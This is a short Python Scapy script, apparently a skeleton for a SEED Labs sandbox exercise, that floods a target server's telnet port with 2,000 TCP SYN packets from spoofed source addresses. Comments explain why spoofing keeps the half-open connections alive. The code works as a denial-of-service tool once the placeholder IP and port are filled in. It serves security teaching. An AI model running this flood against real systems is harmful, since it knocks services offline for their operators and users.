#!/usr/bin/env python3
"""
SYN Flooding Attack - Scapy skeleton (SEED Labs Task 1, adapted).
Fill in every @@@@ yourself - the values are specific to THIS sandbox,
not the ones in the PDF handout.
"""
import random
from scapy.all import IP, TCP, RandShort, send

DST_IP   = "@@@@"   # the server's IP address you found with nmap
DST_PORT = "@@@@"   # the telnet port you found with nmap (NOT 23)
COUNT    = 2000      # increase if the backlog doesn't fill fast enough

# Every SYN below is sent from a different FORGED source address
# (10.1.26.100-250, unused by any machine in this sandbox) - never from the
# attacker's own IP. This is required, not optional: if the source were our
# own address, our own kernel would see the server's unsolicited SYN-ACK
# replies and immediately kill each half-open connection with a RST,
# emptying the backlog as fast as we fill it. Spoofing the source is what
# makes the half-open connections actually stick (see the PDF, Task 1).
for i in range(COUNT):
    spoofed_src = f"10.1.26.{random.randint(100, 250)}"
    pkt = IP(src=spoofed_src, dst=DST_IP) / TCP(sport=RandShort(), dport=int(DST_PORT), flags="S")
    send(pkt, verbose=0)

print(f"Sent {COUNT} spoofed SYN packets to {DST_IP}:{DST_PORT}")
print("Now check (via SSH): ss -tn state syn-recv | wc -l  on the server,")
print("and try opening a brand new telnet connection from a third terminal.")
